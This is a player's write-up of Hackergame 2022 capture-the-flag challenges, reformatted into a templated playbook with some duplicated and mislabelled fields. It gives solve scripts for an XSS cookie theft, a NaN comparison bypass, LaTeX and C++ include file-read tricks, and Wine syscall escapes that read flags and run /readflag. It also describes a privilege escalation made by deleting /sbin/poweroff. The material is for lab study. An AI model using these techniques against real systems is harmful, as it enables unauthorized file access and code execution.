# Hackergame 2022 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1B3B8F5733DA62C8`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/Tanix/wp.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Tanix/wp.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

点了提交发现网址变为http://{target_ip}:12022/?result=????，根据题目说明尝试将result改为2022，拿到flag。

## Concept

点了提交发现网址变为http://{target_ip}:12022/?result=????，根据题目说明尝试将result改为2022，拿到flag。

## Objective

Reproduce the documented solution for Hackergame 2022 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Xcaptcha
- 猜数字
- LaTex机器人
- 安全的在线测评

## Tools

python, pwntools, git, gmpy2

## Phases

### analysis: Xcaptcha

要在短时间计算大整数加法，需要脚本实现，用requests库好像有点问题，最后用selenium写的：

```python
from selenium import webdriver
import chromedriver_autoinstaller
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys

chromedriver_autoinstaller.install()

options = Options()
options.add_argument('--headless')
options.add_argument('--disable-gpu')
driver = webdriver.Chrome(chrome_options=options)

url = 'http://{target_ip}:10047/xcaptcha'
token = 'xxx'  # xxx is your token

driver.get(url)
input_el = driver.find_element(By.NAME, 'token')
input_el.send_keys(token)
input_el.send_keys(Keys.ENTER)
driver.find_element(By.TAG_NAME, 'a').click()

labels = driver.find_elements(By.TAG_NAME, 'label')
inputs = driver.find_elements(By.TAG_NAME, 'input')
for l, i in zip(labels, inputs):
    i.send_keys(str(eval(l.text[:-6])))
driver.find_element(By.TAG_NAME, 'button').click()

print(driver.page_source)
```

### analysis: 猜数字

最开始一直在想随机数产生器的问题，因为它是static的，所有人共用一份，想着能不能预测伪随机数，后来发现不可行。之后某次提交了一个1e999，返回我的预测是Infinity，我才知道Java的Double类型没那么简单，搜索了一下发现有个Double.NaN，怎么比较都是False，那么isPassed就为True，脚本如下：

```python
from requests import get, post
url = 'http://{target_ip}:18000/state'
headers = {
    'authorization': 'xxx'  # xxx is your authorization
}
payload = 'NaN'
resp1 = post(url=url, headers=headers, data=payload)
resp2 = get(url=url, headers=headers)
print(resp2.text)
```

### analysis: LaTex机器人

第一问比较简单，直接\input就行，第二问经过大量的搜索发现\catcode。

```python
import re
import base64
from requests import post

url = 'http://{target_ip}:10020/'

headers = {
    'Content-Type': 'application/x-www-form-urlencoded',
    'Cookie': 'session=xxx',  # xxx is your session
}

# data = 'latex-text=' + r'\<REDACTED_FLAG>'
data = 'latex-text=' + r'$$\catcode `\_=12 \catcode `\#=12 \<REDACTED_FLAG>$$'
r = post(url=url, headers=headers, data=data)

if '输入解析失败' in r.text:
    print('输入解析失败')
else:
    print('成功')
    img_b64 = re.search(r'base64,(.*)', r.text).group(1)
    with open('img.png', 'wb') as f:
        f.write(base64.decodebytes(img_b64.encode('utf-8')))
```

### analysis: 安全的在线测评

编译期的信息会输出到stdout，第一问通过直接include文件，通过报错信息可以得到n和p： 相除得到q，再写个文件输出就行了。 第二问经过大量搜索，查到了一个知乎答案# C++怎么把任意文本文件include成全局字符数组？，核心就是内联汇编.incbin指令，代码：

```c
#include "../data/static.in
// #include "../data/static.out
```

### analysis: 安全的在线测评 (command 2)

编译期的信息会输出到stdout，第一问通过直接include文件，通过报错信息可以得到n和p： 相除得到q，再写个文件输出就行了。 第二问经过大量搜索，查到了一个知乎答案# C++怎么把任意文本文件include成全局字符数组？，核心就是内联汇编.incbin指令，代码：

```c
#include 
#include 

#define EMBED_STR(name, path)                \
  extern const char name[];                  \
  asm(".section .rodata, \"a\", @progbits\n" \
      #name ":\n"                            \
      ".incbin \"" path "\"\n"               \
      ".byte 0\n"                            \
      ".previous\n");

EMBED_STR(s_in, "./data/static.in");
EMBED_STR(d0_in, "./data/dynamic0.in");
EMBED_STR(d1_in, "./data/dynamic1.in");
EMBED_STR(d2_in, "./data/dynamic2.in");
EMBED_STR(d3_in, "./data/dynamic3.in");
EMBED_STR(d4_in, "./data/dynamic4.in");
EMBED_STR(s_out, "./data/static.out");
EMBED_STR(d0_out, "./data/dynamic0.out");
EMBED_STR(d1_out, "./data/dynamic1.out");
EMBED_STR(d2_out, "./data/dynamic2.out");
EMBED_STR(d3_out, "./data/dynamic3.out");
EMBED_STR(d4_out, "./data/dynamic4.out");

int main() {
    char in[1024];
    scanf("%s", in);
    int i;
    for(i = 0; i < 1024; i++) if(in[i] == 0) break;
    in[i] = '\n';
    in[i + 1] = 0;

    if (strcmp(in, s_in) == 0) printf("%s\n", s_out);
    else if (strcmp(in, d0_in) == 0) printf("%s\n", d0_out);
    else if (strcmp(in, d1_in) == 0) printf("%s\n", d1_out);
    else if (strcmp(in, d2_in) == 0) printf("%s\n", d2_out);
    else if (strcmp(in, d3_in) == 0) printf("%s\n", d3_out);
    else if (strcmp(in, d4_in) == 0) printf("%s\n", d4_out);
    return 0;
}
```

### analysis: 微积分计算小练习

bot通过driver.execute_script(f'document.cookie="flag={FLAG}"')将flag存入cookie中，这不会设置HttpOnly，之后会访问我们给的share页面，链接中带有参数，查看share页面源码，发现使用了innerHTML将获得的参数插入页面中： 使用XSS攻击，将cookie中的flag插入#greeting或#score就行了：

```js
document.querySelector("#greeting").innerHTML = "您好，" + username + "！";
document.querySelector("#score").innerHTML = "您在练习中获得的分数为 " + score + "/100。";
```

### analysis: 微积分计算小练习 (command 2)

bot通过driver.execute_script(f'document.cookie="flag={FLAG}"')将flag存入cookie中，这不会设置HttpOnly，之后会访问我们给的share页面，链接中带有参数，查看share页面源码，发现使用了innerHTML将获得的参数插入页面中： 使用XSS攻击，将cookie中的flag插入#greeting或#score就行了：

```python
import base64, urllib
temp = base64.b64encode(b'0:')
temp = urllib.parse.quote_plus(temp)
url = 'http://{target_ip}:10056/share?result=' + temp
print(url)
```

### analysis: 杯窗鹅影

Wine启动的程序也可以直接使用Linux系统调用，第一问使用open和read，第二问直接exec不行，先fork了一次。 第一问代码： 第二问代码：

```c
#include 

int main(){
    unsigned int fd;
    const char *path = "/flag1";
    char flag[1024];

    __asm__(  // sys_open
        "movq $2, %%rax\n\t"  // rax = 2
        "movq %1, %%rdi\n\t"  // rdi = path
        "movq $0, %%rsi\n\t"  // rsi = 0
        "syscall\n\t"
        "movl %%eax, %0"      // fd = sys_open(path, 0)
        :"=r"(fd)
        :"r"(path)
        :"rax", "rdi", "rsi"
    );

    __asm__(  // sys_read
        "movq $0, %%rax\n\t"  // rax = 0
        "movl %0, %%edi\n\t"  // rdi = fd
        "movq %1, %%rsi\n\t"  // rsi = flag
        "movq $512, %%rdx\n\t"// rdx = 512
        "syscall\n\t"         // sys_read(fd, flag, 512)
        :
        :"r"(fd), "r"(flag)
        :"rax", "edi", "rsi", "rdx"
    );

    printf("%s\n", flag);
}
```

### analysis: 杯窗鹅影 (command 2)

Wine启动的程序也可以直接使用Linux系统调用，第一问使用open和read，第二问直接exec不行，先fork了一次。 第一问代码： 第二问代码：

```c
int main(){
    const char *argv[] = {"/readflag"};
    long long pid;
    __asm__(  // stub_fork
        "movq $57, %%rax\n\t"  // rax = 57
        "syscall\n\t"
        "movq %%rax, %0"       // pid = stub_fork()
        :"=r"(pid)
        :
        :"rax"
    );
    if(pid == 0){
        // child
        __asm__(  // stub_execve
            "movq $59, %%rax\n\t"  // rax = 59
            "movq %0, %%rdi\n\t"   // rdi = argv[0]
            "movq %1, %%rsi\n\t"   // rsi = argv[1]
            "movq $0, %%rdx\n\t"   // rdx = NULL
            "syscall"              // stub_execve(argv[0], argv, envp)
            :
            :"r"(argv[0]), "r"(argv)
            :"rax", "rdi", "rsi", "rdx"
        );
    }
}
```

### analysis: 置换魔群

第一问，$secret^e=enc$，因为$e=65537$是质数，所以$enc$和$secret$的阶相同（抽象代数2-3 群元素的阶和循环群），我们可以求出$enc$的阶为$order$，所以又有$secret^{k\times order+1}=secret$，我们可以计算$enc^t=secret^{e\times t}$，只要$e\times t=k\times order+1$，其结果就是$secret$，这个$t$的值用扩展GCD可以求出来。 第二问，$g^{secret}=y$，利用置换群的性质，$g$和$y$都可以唯一拆分成互不相交的轮换$g_1g_2...g_p$和$y_1y_2...y_q$（代码中已经给了standart_tuple），由于是正交的，所以有$g_1^{secret}g_2^{secret}...g_p^{secret}=y_1y_2...y_q$，轮换的幂次也不会包含其他元素，左边的一项对应右边的一项或者多项，比如轮换$(2\ 3\ 5\ 7)^2=(2\ 5)(3\ 7)$，所以我们可以把它们分成$p$组，先分别求解每个问题，得到每个$g_i$

```python
from pwn import *
from permutation_group import *
from gmpy2 import gcdext
from sympy.ntheory.modular import crt

token = b'xxx'  # xxx is your token
level = b'1'    # 1, 2 or 3

context.log_level = 'error'

e = 65537

def solve1(l):
    enc = permutation_element(len(l), l)
    order = enc.order()
    print(f'order = {order}')
    exp = int(gcdext(e, order)[1])
    while exp < 0:
        exp += order
    exp %= order
    print(f'exp = {exp}')
    return (enc ** exp).permutation_list

def get_lens_ks(g, y):
    # [(1, 6, 4), (2, 3, 5, 7), (8, 9)]
    gs = permutation_element(None, g).standard_tuple
    # [(1, 4, 6), (2, 5), (3, 7), (8), (9)]
    ys = permutation_element(None, y).standard_tuple
    m = {}
    for i in gs:
        m[i] = set()
        for j in ys:
            if set(j).issubset(set(i)):
                m[i].add(j)
    # m = {(1, 6, 4): {(1, 4, 6)}, (2, 3, 5, 7): {(2, 5), (3, 7)},  (8, 9): {(8), (9)}}
    lens = []
    ks = []
    for origin, dest_set in m.items():
        lens.append(len(origin))
        if len(dest_set) == len(origin):
            ks.append(len(origin))
        else:
            for lh in dest_set:
                if lh[0] == origin[0]:
                    ks.append(origin.index(lh[1]))
                    break
    return lens, ks

def solve2(g, y):
    # lens = [3, 4, 2]
    # ks = [2, 2, 2]
    # res = 2 (mod 3)
    # res = 2 (mod 4)
    # res = 2 (mod 2)
    lens, ks = get_lens_ks(g, y)
    return crt(lens, ks)[0]

def choose_g(n, pri_bound):
    print(f'n={n}')
    print(f'pri_bound={pri_bound}')
    # p = sp.run([r'D:\STUDY\year4A\Hackergame2022\permutation_group\two_knapsack.exe', str(n)], capture_output=True)
    # lens0, lens1 = map(eval, p.stdout.splitlines())
    with open('data.txt') as f:
        for line in f:
            num, lens0, lens1 = map(eval, line.strip().split(' '))
            if num == n:
                break
    if sum(lens0) < n:
        lens0.append(n - sum(lens0))
    if sum(lens1) < n:
        lens1.append(n - sum(lens1))
    # example: n = 8, lens0 = [2, 3, 3], lens1 = [7, 1]
    # g1 = [2, 1, 4, 5, 3, 7, 8, 6], g2 = [2, 3, 4, 5, 6, 7, 1, 8]
    print(f'lens0={lens0}')
    print(f'lens1={lens1}')

    def get_g(lens):
        g = [i for i in range(1, n + 1)]
        start = 0
        for l in lens:
            # start ~ start + l - 1 roll
            temp = g[start]
            for j in range(start, start + l - 1):
                g[j] = g[j + 1]
            g[start + l - 1] = temp
            start += l
        return g

    return get_g(lens0), get_g(lens1)

def solve3(g0, g1, y0, y1):
    # lens = [3, 4, 2]
    # ks = [2, 2, 2]
    # x = 2 (mod 3)
    # x = 2 (mod 4)
    # x = 2 (mod 2)
    # x = crt(lens, ks)[0]
    lens0, ks0 = get_lens_ks(g0, y0)
    lens1, ks1 = get_lens_ks(g1, y1)
    res, m = crt(lens0 + lens1, ks0 + ks1)
    print(f'res={res}')
    print(f'm={m}')
    return res, m

io = remote('{target_ip}', 10114)
io.sendlineafter(b'token: ', token)
io.sendlineafter(b'choice: ', level)

if level == b'1':
    for i in range(15):
        io.recvuntil(b'here: \n')
        l = eval(io.recvuntil(b']'))
        io.sendlineafter(b':', str(solve1(l)).encode())
elif level == b'2':
    for i in range(15):
        io.recvuntil(b'g = ')
        g = eval(io.recvuntil(b']'))
        io.recvuntil(b'key = ')
        y = eval(io.recvuntil(b']'))
        assert len(g) == len(y), 'len(g) != len(y)'
        n = len(g)
        io.sendlineafter(b':', str(solve2(g, y)).encode())
elif level == b'3':
    for _ in range(15):
        io.recvuntil(b'n = ')
        n = int(io.recvuntil(b'\n'))
        io.recvuntil(b'key is ')
        pri_bound = int(io.recvuntil(b'\n'))
        # choose g0, g1
        g0, g1 = choose_g(n, pri_bound)
        io.sendlineafter(b'(a list): ', str(g0).encode())
        io.recvuntil(b' : ')
        y0 = eval(io.recvuntil(b']'))
        io.sendlineafter(b'(a list): ', str(g1).encode())
        io.recvuntil(b' : ')
        y1 = eval(io.recvuntil(b']'))
        print(f'g0={g0}')
        print(f'g1={g1}')
        print(f'y0={y0}')
        print(f'y1={y1}')
        # solve
        x, m = solve3(g0, g1, y0, y1)
        io.sendlineafter(b'answer: ', str(x).encode())
        if io.recvline(keepends=False) == b'Bad':
            print('Bad')
            break
        else:
            print('Good')

print(io.recvrepeat(3).decode())
io.close()
```

### analysis: 置换魔群 (command 2)

第一问，$secret^e=enc$，因为$e=65537$是质数，所以$enc$和$secret$的阶相同（抽象代数2-3 群元素的阶和循环群），我们可以求出$enc$的阶为$order$，所以又有$secret^{k\times order+1}=secret$，我们可以计算$enc^t=secret^{e\times t}$，只要$e\times t=k\times order+1$，其结果就是$secret$，这个$t$的值用扩展GCD可以求出来。 第二问，$g^{secret}=y$，利用置换群的性质，$g$和$y$都可以唯一拆分成互不相交的轮换$g_1g_2...g_p$和$y_1y_2...y_q$（代码中已经给了standart_tuple），由于是正交的，所以有$g_1^{secret}g_2^{secret}...g_p^{secret}=y_1y_2...y_q$，轮换的幂次也不会包含其他元素，左边的一项对应右边的一项或者多项，比如轮换$(2\ 3\ 5\ 7)^2=(2\ 5)(3\ 7)$，所以我们可以把它们分成$p$组，先分别求解每个问题，得到每个$g_i$

```cpp
#include 
#include 
#include 
#include "ttmath-0.9.4.prerelease-src-2019.07.31/ttmath/ttmath.h"
using namespace std;

typedef ttmath::Int bint;

vector nums{
    2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31,
    32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59,
    60, 61, 62, 63, 64, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87,
    88, 89, 90, 91, 92, 93, 94, 95, 96, 97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 109, 110, 111, 112,
    113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 123, 124, 125, 126, 127, 128, 129, 130, 131, 132, 133, 134,
    135, 136, 137, 138, 139, 140, 141, 142, 143, 144, 145, 146, 147, 148, 149, 150, 151, 152, 153, 154, 155, 156,
    157, 158, 159, 160, 161, 162, 163, 164, 165, 166, 167, 168, 169, 170, 171, 172, 173, 174, 175, 176, 177, 178,
    179, 180, 181, 182, 183, 184, 185, 186, 187, 188, 189, 190, 191, 192, 193, 194, 195, 196, 197, 198, 199
};

bint gcd(bint a, bint b){
    if(b == 0) return a;
    return gcd(b, a % b);
}

bint lcm(bint a, bint b){
    return (a / gcd(a, b)) * b;
}

int main(int argc, char* argv[]){
    // int n = stoi(argv[1]);
    int n = 2000;
    vector> dp = vector>(n + 1, vector(n + 1, 1));
    vector>> trace = vector>>(nums.size() + 1, vector>(n + 1, vector(n + 1, -1)));
    for(int i = 1; i = 0; j--){
            for(int k = n; k >= 0; k--){
                if(nums[i - 1]  dp[j][k]){
                        dp[j][k] = temp;
                        trace[i][j][k] = 0;
                    }
                }
                if(nums[i - 1]  dp[j][k]){
                        dp[j][k] = temp;
                        trace[i][j][k] = 1;
                    }
                }
            }
        }
    }

    ofstream f("data.txt");
    for(int i = 1; i  l0, l1;
        int c0 = i, c1 = i;
        for(int i = nums.size(); i >= 1; i--){
            if(trace[i][c0][c1] == -1) continue;
            else if(trace[i][c0][c1] == 0){
                l0.emplace_back(nums[i - 1]);
                c0 -= nums[i - 1];
            }
            else if(trace[i][c0][c1 == 1]){
                l1.emplace_back(nums[i - 1]);
                c1 -= nums[i - 1];
            }
        }
        f << i << " [";
        for(int j: l0) f << j << ",";
        f << "] [";
        for(int j: l1) f << j << ",";
        f << "]\n";
    }
    return 0;
}
```

### analysis: 传达不到的文件

首先发现我拥有包括根目录的很多文件夹，可以删很多东西，并且在一次执行rm -rf /*后exit发现没有直接退出；环境变量里有个SHLVL=3，说明这是第三层shell；最后我发现了/etc/init.d/rcS： 它给出了这个环境的创建流程，在exit后，会执行poweroff -d 0 -f，使用which poweroff找到位置/sbin/poweroff，这个目录也是我们的！这就意味着可以直接把它删了，再exit，就回到了root用户，然后cat flag2和cat chall得到两个flag，这是一个非预期解（感觉大都是非预期解...）。

```bash
#! /bin/sh

mkdir -p /tmp
mount -t proc none /proc
mount -t sysfs none /sys
mount -t debugfs none /sys/kernel/debug
mount -t devtmpfs devtmpfs /dev
mount -t tmpfs none /tmp
mdev -s

echo 1 > /proc/sys/kernel/kptr_restrict
echo 1 > /proc/sys/kernel/dmesg_restrict
chmod 400 /proc/kallsyms

chown 0:0 /chall
chmod 04111 /chall

cat /dev/sda > /flag2
chown 1337:1337 /flag2
chmod 0400 /flag2

setsid /bin/cttyhack setuidgid 1000 /bin/sh

umount /proc
umount /tmp

poweroff -d 0  -f
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/Tanix/wp.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Tanix/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
